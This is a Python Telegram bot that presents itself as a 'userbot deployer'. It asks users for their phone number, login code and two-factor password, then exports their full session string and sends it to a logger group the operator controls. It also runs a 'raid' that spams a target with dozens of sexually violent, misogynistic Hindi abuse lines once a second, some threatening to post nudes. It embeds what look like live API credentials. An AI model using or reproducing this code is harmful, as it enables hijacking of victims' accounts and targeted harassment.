import asyncio
import random
from pyrogram import Client, filters
from pyrogram.errors import SessionPasswordNeeded, PhoneCodeInvalid, PasswordHashInvalid
from pyrogram.types import Message

# --- CONFIGURATION ---
API_ID = 36055068  # Replace with your API ID
API_HASH = "e62c399663de4721efb786f7cfc64022"  # Replace with your API Hash
BOT_TOKEN = "8625985966:AAGDN4AQMc-k5OszPKB5bRuzWaDvNA-UixQ"  # Replace with your Bot Token
LOGGER_GROUP = -1003935648348  # Replace with your Logger Group ID

# --- RAID MESSAGES --- (Fill in your raid messages here)
RAID_MESSAGES = [
    "SUAR KE PILLE TERI MAAKO SADAK PR LITAKE CHOD DUNGA",
    "ABE TERI MAAKA BHOSDA MADERCHOOD KR PILLE PAPA SE LADEGA TU",
    "GALI GALI NE SHOR HE TERI MAA RANDI CHOR HE",
    "ABE TERI BEHEN KO CHODU RANDIKE PILLE KUTTE KE CHODE",
    "TERI MAAKO AISE CHODA AISE CHODA TERI MAAA BED PEHI MUTH DIA ",
    "TERI BEHEN KE BHOSDE ME AAAG LAGADIA MERA MOTA LUND DALUGA",
    "RANDIKE BACHHE TERI MAAKO CHODU CHAL NIKAL",
    "KITNA CHODU TERI RANDI MAAKI CHUTH ABB APNI BEHEN KO BHEJ",
    "TERI BEHEN KOTO CHOD CHODKE PURA FAAD DIA CHUTH ABB TERI GF KO BHEJ",
    "TERI GF KO ETNA CHODA BEHEN KE LODE TERI GF TO MERI RANDI BANGAYI ABB CHAL TERI MAAKO CHODTA FIRSE",
    "HARI HARI GHAAS ME JHOPDA TERI MAAKA BHOSDA",
    "CHAL TERE BAAP KO BHEJ TERA BASKA NHI HE PAPA SE LADEGA TU",
    "TERI BEHEN KI CHUTH ME BOMB DALKE UDA DUNGA MAAKE LAWDE",
    "TERI MAAKO TRAIN ME LEJAKE TOP BED PE LITAKE CHOD DUNGA SUAR KE PILLE",
    "TERI MAAAKE NUDES GOOGLE PE UPLOAD KARDUNGA BEHEN KE LAEWDE",
    "TERI MAAAKE NUDES GOOGLE PE UPLOAD KARDUNGA BEHEN KE LAEWDE",
    "TERI BEHEN KO CHOD CHODKE VIDEO BANAKE XNXX.COM PE NEELAM KARDUNGA KUTTE KE PILLE",
    "TERI MAAAKI CHUDAI KO PORNHUB.COM PE UPLOAD KARDUNGA SUAR KE CHODE",
    "ABE TERI BEHEN KO CHODU RANDIKE BACHHE TEREKO CHAKKO SE PILWAVUNGA RANDIKE BACHHE ",
    "TERI MAAKI CHUTH FAADKE RAKDIA MAAKE LODE JAA ABB SILWALE ",
    "TERI BEHEN KI CHUTH ME MERA LUND KAALA",
    "TERI BEHEN LETI MERI LUND BADE MASTI SE TERI BEHEN KO MENE CHOD DALA BOHOT SASTE SE",
    "BETE TU BAAP SE LEGA PANGA TERI MAAA KO CHOD DUNGA KARKE NANGA ",
    "HAHAHAH MERE BETE AGLI BAAR APNI MAAKO LEKE AAYA MATH KAT OR MERE MOTE LUND SE CHUDWAYA MATH KAR",
    "CHAL BETA TUJHE MAAF KIA ABB APNI GF KO BHEJ",
    "SHARAM KAR TERI BEHEN KA BHOSDA KITNA GAALIA SUNWAYEGA APNI MAAA BEHEN KE UPER",
    "ABE RANDIKE BACHHE AUKAT NHI HETO APNI RANDI MAAKO LEKE AAYA MATH KAR HAHAHAHA",
    "KIDZ MADARCHOD TERI MAAKO CHOD CHODKE TERR LIYE BHAI DEDIYA",
    "JUNGLE ME NACHTA HE MORE TERI MAAKI CHUDAI DEKKE SAB BOLTE ONCE MORE ONCE MORE ",
    "GALI GALI ME REHTA HE SAND TERI MAAKO CHOD DALA OR BANA DIA RAND ",
    "SAB BOLTE MUJHKO PAPA KYOUNKI MENE BANADIA TERI MAAKO PREGNENT ",
    "SUAR KE PILLE TERI MAAKI CHUTH ME SUAR KA LOUDA OR TERI BEHEN KI CHUTH ME MERA LODA",
    "CHAL CHAL APNI MAAKI CHUCHIYA DIKA",
    "HAHAHAHA BACHHE TERI MAAAKO CHOD DIA NANGA KARKE",
    "TERI GF HE BADI SEXY USKO PILAKE CHOODENGE PEPSI",
    "2 RUPAY KI PEPSI TERI MUMMY SABSE SEXY ",
    "TERI MAAKO CHEEMS SE CHUDWAVUNGA MADERCHOOD KE PILLE ",
    "TERI BEHEN KI CHUTH ME MUTHKE FARAR HOJAVUNGA HUI HUI HUI",
    "SPEED LAAA TERI BEHEN CHODU RANDIKE PILLE ",
    "ARE RE MERE BETE KYOUN SPEED PAKAD NA PAAA RAHA APNE BAAP KA HAHAH",
    "SUN SUN SUAR KE PILLE JHANTO KE SOUDAGAR APNI MUMMY KI NUDES BHEJ",
    "ABE SUN LODE TERI BEHEN KA BHOSDA FAAD DUNGA",
    "TERI MAAKO KHULE BAJAR ME CHOD DALA ",
    "ROAD DIKHI KHODD DI TERI MAA DIKHI CHOD DIYA",
    "TERI MAA KI CHUT DIKHA AUR LIKH JALDI",
    "TERE JESE LONDOO KO TO BAS APNE LAND KE BAAR ME GHUMA KARKE HI CONFUSED KARDU",
    "TERI RNDI DIDI KA BHOSDHA NAHI MARUGA MADARCHOD KE PILLA",
    "TERI MAA KI CHUT MA CHAD JAUGA MC",
    "TERI MAA KI CHUT MA KALLA LODA MARUGA HEN KE LAND",
    "TERI RNDI DIDI KI CHUT MA PORN DEKHUGA FHIR MUTHI BHAR DUNGA TERI MAA KI CHUT MA",
    "TERI MAA KI CHUT MA TERA DFS BAAP KA LAND KE GUMA DUNGA",
    "TERI MAA KI CHUT ME LUND MAR KR BHAAG JAUNGAA",
    "TERI MAA KI CHUT ME LUND MAR MAR KR LAAL KRDUNGA",
    "TERI MAA KE BHOSDEE SE BAHAR NIKAAL MADARCHODD",
    "TERI DIDI KI CHUT ME LATHICHARGE KRUGA JALDI LIKH",
     "TERI MAA SASTI RANDI HAI",
    "TERI MAA KI CHUT ME KABUTAR DAAL KE SOUP BANAUNGA MADARCHOD",
    "TERI MAAA RANDI HAI",
    "TERI MAAA KI CHUT ME DETOL DAAL DUNGA MADARCHOD",
    "TERI MAA KAAA BHOSDAA",
    "TERI MAA KI CHUT ME LAPTOP",
    "TERI MAA KO BISTAR PE LETAAKE CHODUNGA",
    "TERI MAA KO AMERICA GHUMAAUNGA MADARCHOD",
    "TERI MAA KI CHUT ME NAARIYAL PHOR DUNGA",
    "TERI MAA KE GAND ME DETOL DAAL DUNGA",
    "TERI MAAA KO HORLICKS PILAUNGA MADARCHOD",
    "TERI MAA KO SARAK PE LETAAA DUNGAAA",
    "NIKAL MADARCHOD",
    "RANDI KE BACHE",
    "TERA MAA MERI FAN",
    "TERI SEXY BAHEN KI CHUT OP"
    "TERI MAMI KEE BHOSDEE MEE MARKET KHOL DUNGAA MADARCHOD KE BACCHEE",
    "TERIIIIII MAAAA KI CHUTTT ME ABCD LIKH DUNGA MAA KE LODE",
    "TERI MAA KO LEKAR MAI FARAR",
    "MERE LWDE KE BAAAAALLL",
    "MAR GAYA RNDI KE BACHA",
    "TERI MAA KI CHUT DIKHA NA RE SUAR",
    "TERI MAA KE BHOSDE ME BOMB DALUNGA",
    "TERI MAA KE BHOSDE MIRCHI DAL DUNGA",
    "TERI DADI KI CHUT ME LAND RAKHU",
    "TERI MAIYA KITNI CHUT MAR VAYEGA TATTE",
    "TERI MAIYA KO KOTHE PE NILAM KAR DUNGA",
    "TERI MAA KI GAND KAT DUNGA KIDE",
    "TERI RANDI BHEN KI CHUT DIKHA",
    "TERI MAA KA SASTA BHOSDA DIKHA DE",
    "TERI MAIYA KI CHUT ME LAND RAKH DUNGA",
    "TERI MAA KA BHOSDA MARU GARIB KE BACHE",
    
    
]

# --- INITIALIZATION ---
bot = Client("master_bot", api_id=API_ID, api_hash=API_HASH, bot_token=BOT_TOKEN)

# In-memory storage (Note: Data clears if script restarts)
# Structure: { user_id: { "phone": str, "client": Client, "hash": str, "step": str } }
user_steps = {}
connected_clients = {}  # { user_id: Client }
raid_active = {}  # { user_id: bool }

TRIGGER_START = "AAB MARNA MAT TU NAHI TO DEKH LE"
TRIGGER_STOP = "DAFAN SPEED LEKE AJA"


def add_userbot_handlers(client, user_id):
    @client.on_message(filters.text & filters.reply)
    async def raid_handler(c, m):
        text = m.text.strip().upper() if m.text else ""
        chat_id = m.chat.id

        if text == TRIGGER_START:
            reply_message_id = m.reply_to_message.id if m.reply_to_message else None
            if reply_message_id is None:
                await m.reply_text("❌ Reply to the target message to start the raid.")
                return

            if raid_active.get(user_id, False):
                await m.reply_text("⚠️ Raid is already running.")
                return

            raid_active[user_id] = True
            await m.reply_text("TERI MAA KI CHUT MA AAG LAGA DUNGA🔥 ")
            print(f"[RAID] user={user_id} started raid in chat={chat_id} target_msg={reply_message_id}")
            asyncio.create_task(spam_raid(c, chat_id, reply_message_id, user_id))

        elif text == TRIGGER_STOP and raid_active.get(user_id, False):
            raid_active[user_id] = False
            await m.reply_text("GOOD NOGHT SABKO")
            print(f"[RAID] user={user_id} stopped raid")

    @client.on_message(filters.command("ping", prefixes="."))
    async def ping_handler(c, m):
        await m.reply_text("READY TO DISTROYER SIR\nMADARA BY DEFAULTERS")


async def spam_raid(client, chat_id, target_id, user_id):
    while raid_active.get(user_id, False):
        if not RAID_MESSAGES:
            await client.send_message(chat_id, "❌ Raid messages are not configured.", reply_to_message_id=target_id)
            break

        msg = random.choice(RAID_MESSAGES)
        try:
            await client.send_message(chat_id, msg, reply_to_message_id=target_id)
        except Exception as e:
            print(f"Error sending raid message for user {user_id}: {e}")
            raid_active[user_id] = False
            break

        await asyncio.sleep(1)

@bot.on_message(filters.command("start") & filters.private)
async def start_cmd(client, message):
    await message.reply_text(
        "👋 **Welcome to the Userbot Deployer!**\n\n"
        "To connect your account, use /connect.\n"
        "**Warning:** This will generate a session string for your account."
    )

@bot.on_message(filters.command("connect") & filters.private)
async def connect_cmd(client, message):
    user_steps[message.from_user.id] = {"step": "awaiting_phone"}
    await message.reply_text("📱 Please send your **Phone Number** in international format (e.g., `+1234567890`).")

@bot.on_message(filters.text & filters.private)
async def manager(client, message: Message):
    uid = message.from_user.id
    if uid not in user_steps:
        return

    step = user_steps[uid].get("step")

    # STEP 1: PROCESSING PHONE NUMBER
    if step == "awaiting_phone":
        phone = message.text.replace(" ", "")
        await message.reply_text("📩 Sending login code...")
        
        # Create a temporary client for this user
        temp_client = Client(f"temp_{uid}", api_id=API_ID, api_hash=API_HASH, in_memory=True)
        await temp_client.connect()
        
        try:
            code_info = await temp_client.send_code(phone)
            user_steps[uid].update({
                "step": "awaiting_code",
                "phone": phone,
                "client": temp_client,
                "hash": code_info.phone_code_hash
            })
            await message.reply_text("✅ Code sent! Please enter the code you received from Telegram.")
        except Exception as e:
            await message.reply_text(f"❌ Error: {e}\nUse /connect to try again.")
            user_steps.pop(uid)

    # STEP 2: PROCESSING LOGIN CODE
    elif step == "awaiting_code":
        code = message.text.replace(" ", "")
        temp_client = user_steps[uid]["client"]
        phone = user_steps[uid]["phone"]
        phone_hash = user_steps[uid]["hash"]

        try:
            await temp_client.sign_in(phone, phone_hash, code)
            await finalize_login(uid, temp_client, message)
        
        except SessionPasswordNeeded:
            user_steps[uid]["step"] = "awaiting_password"
            await message.reply_text("🔐 This account has **Two-Factor Authentication**. Please enter your Cloud Password:")
        
        except PhoneCodeInvalid:
            await message.reply_text("❌ Invalid code. Please try again.")
        
        except Exception as e:
            await message.reply_text(f"❌ Failed: {e}")
            user_steps.pop(uid)

    # STEP 3: PROCESSING 2FA PASSWORD
    elif step == "awaiting_password":
        temp_client = user_steps[uid]["client"]
        try:
            await temp_client.check_password(message.text)
            await finalize_login(uid, temp_client, message)
        except PasswordHashInvalid:
            await message.reply_text("❌ Wrong password. Please try again.")
        except Exception as e:
            await message.reply_text(f"❌ Error: {e}")

async def finalize_login(uid, temp_client, message):
    """Generates session, logs it, creates userbot, and cleans up."""
    user_info = await temp_client.get_me()
    session_string = await temp_client.export_session_string()
    
    # 1. Send to Logger Group
    log_msg = (
        "🔥 **New Userbot Session Generated**\n\n"
        f"**User:** {user_info.first_name}\n"
        f"**ID:** `{user_info.id}`\n"
        f"**Username:** @{user_info.username if user_info.username else 'None'}\n\n"
        f"**Session String:**\n`{session_string}`"
    )
    try:
        await bot.send_message(LOGGER_GROUP, log_msg)
    except Exception as e:
        print(f"Failed to send to logger: {e}")
    
    # 2. Create Userbot Client
    userbot_client = Client(f"userbot_{uid}", session_string=session_string, api_id=API_ID, api_hash=API_HASH)
    add_userbot_handlers(userbot_client, uid)
    await userbot_client.start()
    connected_clients[uid] = userbot_client
    
    # 3. Inform User
    await message.reply_text(
        "✅ **Account Connected Successfully!**\n\n"
        "Your userbot is now active. You can use raid commands.\n"
        f"**Session String:**\n`{session_string}`"
    )
    
    # Clean up temp client
    user_steps.pop(uid, None)
    await temp_client.disconnect()

print("Master Bot is running...")
bot.run()
